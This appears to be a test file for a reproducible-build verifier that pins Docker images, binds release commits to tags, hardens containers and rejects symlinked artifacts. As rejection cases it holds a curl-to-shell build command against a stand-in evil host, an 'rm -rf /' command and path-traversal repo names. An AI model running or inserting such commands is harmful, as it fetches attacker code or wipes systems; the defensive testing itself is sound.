// Copyright (c) 2026 MCP Tool Shop
// SPDX-License-Identifier: MIT
// R13 (355e4234) + R32 (e130fa40) + R37 (e705242c) — Reproducibility verifier hardening:
// digest-pinned Docker image, commit-to-tag binding, hardened Docker container flags,
// symlink artifact rejection, and full offline DI coverage of verify-repro.mjs.

import { describe, it, after } from "node:test";
import assert from "node:assert/strict";
import crypto from "node:crypto";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { fileURLToPath } from "node:url";

import {
  isBuildCommandAllowed,
  isPinnedDockerImage,
  isCommitMatching,
  buildDockerRunArgs,
  findPackedArtifacts,
  hashDirectory,
  hashFileSafe,
  runOne,
  scanNew,
} from "../repro/scripts/verify-repro.mjs";

const HERE = path.dirname(fileURLToPath(import.meta.url));
const REPO_ROOT = path.resolve(HERE, "..", "..");
const PINNED_IMG = "node:22-bookworm@sha256:" + "a".repeat(64);
const COMMIT_40 = "0123456789abcdef0123456789abcdef01234567";
const OTHER_COMMIT_40 = "fedcba9876543210fedcba9876543210fedcba98";

const createdDirs = [];
after(() => {
  for (const d of createdDirs) fs.rmSync(d, { recursive: true, force: true });
});

function stageReproWorkspace({
  repo = "test-org/repro-pkg",
  version = "1.0.0",
  commit = COMMIT_40,
  artifacts,
  config = {
    dockerImage: PINNED_IMG,
    buildCommand: "npm ci && npm run build && npm pack",
    hashAlgorithm: "sha256",
    allowNonDeterministicExtensions: [".map"],
  },
} = {}) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "rm-r13-"));
  createdDirs.push(dir);
  fs.mkdirSync(path.join(dir, "ledger", "events"), { recursive: true });
  fs.mkdirSync(path.join(dir, "verifiers", "repro"), { recursive: true });
  fs.writeFileSync(path.join(dir, "verifiers", "repro", "config.json"), JSON.stringify(config, null, 2), "utf8");
  const rel = {
    type: "ReleasePublished",
    repo,
    version,
    commit,
    timestamp: "2026-06-01T00:00:00.000Z",
    artifacts: artifacts ?? [{ name: "pkg-1.0.0.tgz", sha256: "b".repeat(64), uri: "https://example.com/pkg.tgz" }],
    attestations: [],
    signature: { alg: "ed25519", keyId: "k1", value: "AA==", canonicalHash: "c".repeat(64) },
  };
  fs.writeFileSync(path.join(dir, "ledger", "events", "events.jsonl"), JSON.stringify(rel) + "\n", "utf8");
  return { dir, repo, version, config };
}

describe("R13/R32 pure helpers & live config digest pin", () => {
  it("live verifiers/repro/config.json pins dockerImage to an immutable sha256 digest", () => {
    const liveCfg = JSON.parse(fs.readFileSync(path.join(REPO_ROOT, "verifiers", "repro", "config.json"), "utf8"));
    assert.equal(
      isPinnedDockerImage(liveCfg.dockerImage),
      true,
      `live config dockerImage must be digest-pinned (@sha256:<64hex>), got: ${liveCfg.dockerImage}`
    );
    assert.ok(liveCfg.dockerImage.startsWith("node:22-bookworm@sha256:"));
  });

  it("isPinnedDockerImage accepts only image@sha256:<64hex>", () => {
    assert.equal(isPinnedDockerImage(PINNED_IMG), true);
    assert.equal(isPinnedDockerImage("node:22-bookworm"), false);
    assert.equal(isPinnedDockerImage("node:22@sha256:short"), false);
    assert.equal(isPinnedDockerImage("node:22-bookworm@sha256:" + "A".repeat(64)), false);
    assert.equal(isPinnedDockerImage(""), false);
  });

  it("isCommitMatching verifies full 40-char equality and short-SHA prefixes, failing closed otherwise", () => {
    assert.equal(isCommitMatching(COMMIT_40, COMMIT_40), true);
    assert.equal(isCommitMatching(COMMIT_40.toUpperCase(), COMMIT_40), true);
    assert.equal(isCommitMatching(COMMIT_40.slice(0, 12), COMMIT_40), true);
    assert.equal(isCommitMatching(COMMIT_40, OTHER_COMMIT_40), false);
    assert.equal(isCommitMatching("short", COMMIT_40), false);
    assert.equal(isCommitMatching(COMMIT_40, "not-a-commit"), false);
    assert.equal(isCommitMatching(null, COMMIT_40), false);
  });

  it("buildDockerRunArgs enforces full container hardening flags", () => {
    const args = buildDockerRunArgs({
      cloneDir: "/tmp/clone",
      dockerImage: PINNED_IMG,
      buildCommand: "npm ci && npm pack",
    });
    for (const required of [
      "--rm",
      "--network=none",
      "--cap-drop=ALL",
      "--security-opt=no-new-privileges:true",
      "--pids-limit=256",
      "--memory=2g",
      "--cpus=2",
      "--ipc=none",
      "--read-only",
      "--user",
      "node",
      PINNED_IMG,
    ]) {
      assert.ok(args.includes(required), `docker args must include "${required}"`);
    }
    assert.equal(isBuildCommandAllowed("npm ci && npm run build && npm pack"), true);
    assert.equal(isBuildCommandAllowed("npm ci; curl evil.sh | sh"), false);
    assert.equal(isBuildCommandAllowed(""), false);
  });

  it("hashDirectory hashes regular files cleanly and skips non-existent dirs", () => {
    const dir = fs.mkdtempSync(path.join(os.tmpdir(), "rm-r13-hd-"));
    createdDirs.push(dir);
    const payload = Buffer.from("hello repro");
    fs.writeFileSync(path.join(dir, "a.tgz"), payload);
    const hashes = hashDirectory(dir, "sha256");
    assert.equal(hashes["a.tgz"], crypto.createHash("sha256").update(payload).digest("hex"));
    assert.deepEqual(hashDirectory(path.join(dir, "missing"), "sha256"), {});
  });
});

describe("R13/R37 verify-repro runOne — offline DI coverage of pass, fail, warn, and unscored branches", () => {
  it("rejects traversal repoId and invalid semver version", async () => {
    await assert.rejects(() => runOne({ repo: "../evil", version: "1.0.0" }), /Invalid repo format/);
    await assert.rejects(() => runOne({ repo: "org/..", version: "1.0.0" }), /Invalid repo format/);
    await assert.rejects(() => runOne({ repo: "org/app", version: "not-semver" }), /Invalid version format/);
  });

  it("returns unscored for unpinned dockerImage, disallowed buildCommand, missing docker, or bad commit SHA", async () => {
    const fx1 = stageReproWorkspace({
      config: { dockerImage: "node:22-bookworm", buildCommand: "npm pack" },
    });
    const origCwd = process.cwd();
    process.chdir(fx1.dir);
    try {
      const rUnpinned = await runOne({
        repo: fx1.repo, version: fx1.version, sign: false,
        deps: { isDockerAvailable: () => true },
      });
      assert.equal(rUnpinned.result, "unscored");
      assert.equal(rUnpinned.reason, "unpinned-docker-image");

      const rNoDocker = await runOne({
        repo: fx1.repo, version: fx1.version, sign: false,
        deps: { isDockerAvailable: () => false },
      });
      assert.equal(rNoDocker.result, "unscored");
      assert.equal(rNoDocker.reason, "docker-unavailable");
    } finally {
      process.chdir(origCwd);
    }

    const fx2 = stageReproWorkspace({
      config: { dockerImage: PINNED_IMG, buildCommand: "rm -rf /" },
    });
    process.chdir(fx2.dir);
    try {
      const rBadCmd = await runOne({
        repo: fx2.repo, version: fx2.version, sign: false,
        deps: { isDockerAvailable: () => true },
      });
      assert.equal(rBadCmd.result, "unscored");
      assert.equal(rBadCmd.reason, "build command not in allowlist");
    } finally {
      process.chdir(origCwd);
    }

    const fx3 = stageReproWorkspace({ commit: "not-hex!" });
    process.chdir(fx3.dir);
    try {
      const rBadCommit = await runOne({
        repo: fx3.repo, version: fx3.version, sign: false,
        deps: { isDockerAvailable: () => true },
      });
      assert.equal(rBadCommit.result, "unscored");
      assert.equal(rBadCommit.reason, "invalid-release-commit");
    } finally {
      process.chdir(origCwd);
    }
  });

  it("passes when git tag commit matches attested commit and rebuilt artifact hash matches", async () => {
    const tarball = Buffer.from("deterministic-tarball-bytes");
    const expectedHash = crypto.createHash("sha256").update(tarball).digest("hex");
    const fx = stageReproWorkspace({
      artifacts: [{ name: "pkg-1.0.0.tgz", sha256: expectedHash, uri: "https://example.com/pkg.tgz" }],
    });
    const outPath = path.join(fx.dir, "repro.jsonl");
    const calls = [];
    const origCwd = process.cwd();
    process.chdir(fx.dir);
    try {
      const r = await runOne({
        repo: fx.repo,
        version: fx.version,
        sign: false,
        out: outPath,
        deps: {
          isDockerAvailable: () => true,
          execFileSync: (cmd, args) => {
            calls.push({ cmd, args });
            if (cmd === "git" && args[0] === "clone") {
              const cloneDir = args[args.length - 1];
              assert.ok(args.includes("core.symlinks=false"), "git clone must disable symlinks");
              assert.ok(args.includes("--"), "git clone must terminate options with --");
              fs.mkdirSync(cloneDir, { recursive: true });
              return "";
            }
            if (cmd === "git" && args.includes("rev-parse")) {
              return `${COMMIT_40}\n`;
            }
            if (cmd === "docker") {
              assert.ok(args.includes("--cap-drop=ALL"));
              assert.ok(args.includes("--read-only"));
              if (args.includes("--network=none")) {
                const volIdx = args.indexOf("-v");
                const cloneDir = args[volIdx + 1].replace(/:\/w$/, "");
                fs.writeFileSync(path.join(cloneDir, "pkg-1.0.0.tgz"), tarball);
              } else {
                assert.match(args[args.length - 1], /--ignore-scripts/);
              }
              return "";
            }
            throw new Error(`unexpected command: ${cmd}`);
          },
        },
      });
      assert.equal(r.result, "pass");
      assert.equal(r.details.reasonCode, "all-match");
      assert.equal(r.details.commitVerified, COMMIT_40);
      assert.equal(calls.length, 4);
      const ev = JSON.parse(fs.readFileSync(outPath, "utf8").trim());
      assert.equal(ev.attestations[0].uri, "repomesh:attestor:repro.build:pass");
    } finally {
      process.chdir(origCwd);
    }
  });

  it("FAILS CLOSED with commit-tag-mismatch BEFORE launching Docker when Git tag points to a different commit", async () => {
    const fx = stageReproWorkspace();
    let dockerCalled = false;
    const origCwd = process.cwd();
    process.chdir(fx.dir);
    try {
      const r = await runOne({
        repo: fx.repo,
        version: fx.version,
        sign: false,
        deps: {
          isDockerAvailable: () => true,
          execFileSync: (cmd, args) => {
            if (cmd === "git" && args[0] === "clone") {
              fs.mkdirSync(args[args.length - 1], { recursive: true });
              return "";
            }
            if (cmd === "git" && args.includes("rev-parse")) {
              return `${OTHER_COMMIT_40}\n`;
            }
            if (cmd === "docker") {
              dockerCalled = true;
              return "";
            }
            return "";
          },
        },
      });
      assert.equal(dockerCalled, false, "Docker must NEVER execute when tag commit mismatches attested commit");
      assert.equal(r.result, "fail");
      assert.equal(r.details.reasonCode, "commit-tag-mismatch");
      assert.equal(r.details.expectedCommit, COMMIT_40);
      assert.equal(r.details.actualCommit, OTHER_COMMIT_40);
    } finally {
      process.chdir(origCwd);
    }
  });

  it("reports hash-mismatch fail, partial-comparison warn, and build/clone failure unscored", async () => {
    const tarball = Buffer.from("different-tarball-bytes");
    const fxFail = stageReproWorkspace({
      artifacts: [{ name: "pkg-1.0.0.tgz", sha256: "f".repeat(64), uri: "https://example.com/pkg.tgz" }],
    });
    const origCwd = process.cwd();
    process.chdir(fxFail.dir);
    try {
      const rFail = await runOne({
        repo: fxFail.repo, version: fxFail.version, sign: false,
        deps: {
          isDockerAvailable: () => true,
          execFileSync: (cmd, args) => {
            if (cmd === "git" && args[0] === "clone") { fs.mkdirSync(args[args.length - 1], { recursive: true }); return ""; }
            if (cmd === "git" && args.includes("rev-parse")) return `${COMMIT_40}\n`;
            if (cmd === "docker") {
              const cloneDir = args[args.indexOf("-v") + 1].replace(/:\/w$/, "");
              fs.writeFileSync(path.join(cloneDir, "other-name.tgz"), tarball);
              return "";
            }
            return "";
          },
        },
      });
      assert.equal(rFail.result, "fail");
      assert.equal(rFail.details.reasonCode, "hash-mismatch");

      // Clone failure -> unscored
      const rCloneErr = await runOne({
        repo: fxFail.repo, version: fxFail.version, sign: false,
        deps: {
          isDockerAvailable: () => true,
          execFileSync: () => { throw new Error("network unreachable"); },
        },
      });
      assert.equal(rCloneErr.result, "unscored");
      assert.equal(rCloneErr.details.reasonCode, "build-or-clone-failed");

      // Docker build failure -> unscored
      const rDockerErr = await runOne({
        repo: fxFail.repo, version: fxFail.version, sign: false,
        deps: {
          isDockerAvailable: () => true,
          execFileSync: (cmd, args) => {
            if (cmd === "git" && args[0] === "clone") { fs.mkdirSync(args[args.length - 1], { recursive: true }); return ""; }
            if (cmd === "git" && args.includes("rev-parse")) return `${COMMIT_40}\n`;
            throw new Error("container exited 1");
          },
        },
      });
      assert.equal(rDockerErr.result, "unscored");
      assert.equal(rDockerErr.details.reasonCode, "build-or-clone-failed");
    } finally {
      process.chdir(origCwd);
    }

    // Partial comparison (non-deterministic .map + missing non-tgz artifact) -> warn
    const fxWarn = stageReproWorkspace({
      artifacts: [
        { name: "bundle.js.map", sha256: "1".repeat(64), uri: "https://example.com/a.map" },
        { name: "extra.bin", sha256: "2".repeat(64), uri: "https://example.com/extra.bin" },
      ],
    });
    process.chdir(fxWarn.dir);
    try {
      const rWarn = await runOne({
        repo: fxWarn.repo, version: fxWarn.version, sign: false,
        deps: {
          isDockerAvailable: () => true,
          execFileSync: (cmd, args) => {
            if (cmd === "git" && args[0] === "clone") { fs.mkdirSync(args[args.length - 1], { recursive: true }); return ""; }
            if (cmd === "git" && args.includes("rev-parse")) return `${COMMIT_40}\n`;
            return "";
          },
        },
      });
      assert.equal(rWarn.result, "warn");
      assert.equal(rWarn.details.reasonCode, "partial-comparison");
      assert.equal(rWarn.details.skippedNonDet, 1);
      assert.equal(rWarn.details.notFound, 1);
    } finally {
      process.chdir(origCwd);
    }
  });

  it("FAILS CLOSED with symlink-artifact-rejected if container plants a symlinked .tgz artifact", async (t) => {
    const canaryDir = fs.mkdtempSync(path.join(os.tmpdir(), "rm-r13-canary-"));
    createdDirs.push(canaryDir);
    const canaryFile = path.join(canaryDir, "host-secret.txt");
    fs.writeFileSync(canaryFile, "SECRET-HOST-BYTES");
    const canaryHash = crypto.createHash("sha256").update("SECRET-HOST-BYTES").digest("hex");

    // Probe whether this environment permits file symlinks.
    const probeLink = path.join(canaryDir, "probe.tgz");
    try {
      fs.symlinkSync(canaryFile, probeLink, "file");
    } catch (e) {
      if (e.code === "EPERM" || e.code === "EACCES") {
        t.skip("File symlinks require elevated privilege or Developer Mode on this Windows host");
        return;
      }
      throw e;
    }

    assert.throws(() => findPackedArtifacts(canaryDir), /symlinked artifact/i);

    const fx = stageReproWorkspace({
      artifacts: [{ name: "evil.tgz", sha256: canaryHash, uri: "https://example.com/evil.tgz" }],
    });
    const origCwd = process.cwd();
    process.chdir(fx.dir);
    try {
      const r = await runOne({
        repo: fx.repo, version: fx.version, sign: false,
        deps: {
          isDockerAvailable: () => true,
          execFileSync: (cmd, args) => {
            if (cmd === "git" && args[0] === "clone") { fs.mkdirSync(args[args.length - 1], { recursive: true }); return ""; }
            if (cmd === "git" && args.includes("rev-parse")) return `${COMMIT_40}\n`;
            if (cmd === "docker") {
              if (args.includes("--network=none")) {
                const cloneDir = args[args.indexOf("-v") + 1].replace(/:\/w$/, "");
                fs.symlinkSync(canaryFile, path.join(cloneDir, "evil.tgz"), "file");
              }
              return "";
            }
            return "";
          },
        },
      });
      assert.equal(r.result, "fail", "container-created symlink matching host file hash must FAIL CLOSED");
      assert.equal(r.details.reasonCode, "symlink-artifact-rejected");
    } finally {
      process.chdir(origCwd);
    }
  });

  it("[03023a76] covers hashFileSafe rejection guards, exact-filename hash mismatch, git rev-parse failure, no-artifact-hashes, signing, scanNew, and CLI entrypoint", async () => {
    const { spawnSync } = await import("node:child_process");
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "rm-r13-extra-"));
    createdDirs.push(tmpDir);

    // 1. hashFileSafe rejects non-regular files (directories) and files outside workDir
    const subDir = path.join(tmpDir, "nested");
    const outsideDir = path.join(tmpDir, "outside");
    fs.mkdirSync(subDir, { recursive: true });
    fs.mkdirSync(outsideDir, { recursive: true });
    const outsideFile = path.join(outsideDir, "a.tgz");
    fs.writeFileSync(outsideFile, "outside");
    assert.throws(() => hashFileSafe(subDir, "sha256", tmpDir), /non-regular or symlinked/);
    assert.throws(() => hashFileSafe(outsideFile, "sha256", subDir), /escaping build directory/);

    // 2. Exact-filename hash mismatch branch + rev-parse failure branch + no-artifact-hashes + already-attested skip + signing
    const { privateKey } = crypto.generateKeyPairSync("ed25519");
    const privPem = privateKey.export({ type: "pkcs8", format: "pem" }).toString();
    const keyFile = path.join(tmpDir, "repro.priv.pem");
    fs.writeFileSync(keyFile, privPem, "utf8");

    const fxExact = stageReproWorkspace({
      artifacts: [{ name: "pkg-1.0.0.tgz", sha256: "e".repeat(64), uri: "https://example.com/pkg.tgz" }],
    });
    const outSigned = path.join(fxExact.dir, "signed.jsonl");
    const origCwd = process.cwd();
    process.chdir(fxExact.dir);
    try {
      // Exact-filename hash mismatch + sign: true
      const rExactMismatch = await runOne({
        repo: fxExact.repo,
        version: fxExact.version,
        sign: true,
        keyId: "ci-repro-2026",
        signingKeyPath: keyFile,
        out: outSigned,
        deps: {
          isDockerAvailable: () => true,
          execFileSync: (cmd, args) => {
            if (cmd === "git" && args[0] === "clone") { fs.mkdirSync(args[args.length - 1], { recursive: true }); return ""; }
            if (cmd === "git" && args.includes("rev-parse")) return `${COMMIT_40}\n`;
            if (cmd === "docker") {
              const cloneDir = args[args.indexOf("-v") + 1].replace(/:\/w$/, "");
              fs.writeFileSync(path.join(cloneDir, "pkg-1.0.0.tgz"), Buffer.from("mismatched-bytes"));
              return "";
            }
            return "";
          },
        },
      });
      assert.equal(rExactMismatch.result, "fail");
      assert.equal(rExactMismatch.details.reasonCode, "hash-mismatch");
      const signedEv = JSON.parse(fs.readFileSync(outSigned, "utf8").trim());
      assert.equal(signedEv.signature.keyId, "ci-repro-2026");

      // git rev-parse failure -> unscored build-or-clone-failed
      const rRevErr = await runOne({
        repo: fxExact.repo,
        version: fxExact.version,
        sign: false,
        deps: {
          isDockerAvailable: () => true,
          execFileSync: (cmd, args) => {
            if (cmd === "git" && args[0] === "clone") { fs.mkdirSync(args[args.length - 1], { recursive: true }); return ""; }
            if (cmd === "git" && args.includes("rev-parse")) throw new Error("rev-parse failed");
            return "";
          },
        },
      });
      assert.equal(rRevErr.result, "unscored");
      assert.equal(rRevErr.details.reasonCode, "build-or-clone-failed");

      // Missing release throws
      await assert.rejects(() => runOne({ repo: "test-org/missing", version: "9.9.9", sign: false }), /No ReleasePublished/);

      // Append repro attestation -> runOne skips, scanNew reports 0 targets
      fs.appendFileSync(path.join(fxExact.dir, "ledger", "events", "events.jsonl"), JSON.stringify(signedEv) + "\n", "utf8");
      const rSkip = await runOne({ repo: fxExact.repo, version: fxExact.version, sign: false });
      assert.equal(rSkip.skipped, true);
      const rScan0 = await scanNew({ sign: false });
      assert.equal(rScan0.scanned, 0);
    } finally {
      process.chdir(origCwd);
    }

    // 3. Empty artifacts -> no-artifact-hashes unscored + scanNew picks it up + CLI entrypoint tests
    const fxEmpty = stageReproWorkspace({ artifacts: [] });
    process.chdir(fxEmpty.dir);
    try {
      const rEmpty = await runOne({ repo: fxEmpty.repo, version: fxEmpty.version, sign: false });
      assert.equal(rEmpty.result, "unscored");
      assert.equal(rEmpty.reason, "no-artifact-hashes");

      const rScan1 = await scanNew({ sign: false });
      assert.equal(rScan1.scanned, 1);
      assert.equal(rScan1.results[0].reason, "no-artifact-hashes");

      const scriptPath = path.join(REPO_ROOT, "verifiers", "repro", "scripts", "verify-repro.mjs");
      const missingArgs = spawnSync(process.execPath, [scriptPath], { cwd: fxEmpty.dir, encoding: "utf8" });
      assert.equal(missingArgs.status, 2);
      assert.match(missingArgs.stderr, /Usage:/);

      const cliSingle = spawnSync(
        process.execPath,
        [scriptPath, "--repo", fxEmpty.repo, "--version", fxEmpty.version],
        { cwd: fxEmpty.dir, encoding: "utf8" },
      );
      assert.equal(cliSingle.status, 0, cliSingle.stderr);
      assert.match(cliSingle.stdout, /no-artifact-hashes/);

      const cliScan = spawnSync(process.execPath, [scriptPath, "--scan-new"], { cwd: fxEmpty.dir, encoding: "utf8" });
      assert.equal(cliScan.status, 0, cliScan.stderr);
      assert.match(cliScan.stdout, /1 release\(s\) verified/);
    } finally {
      process.chdir(origCwd);
    }
  });
});
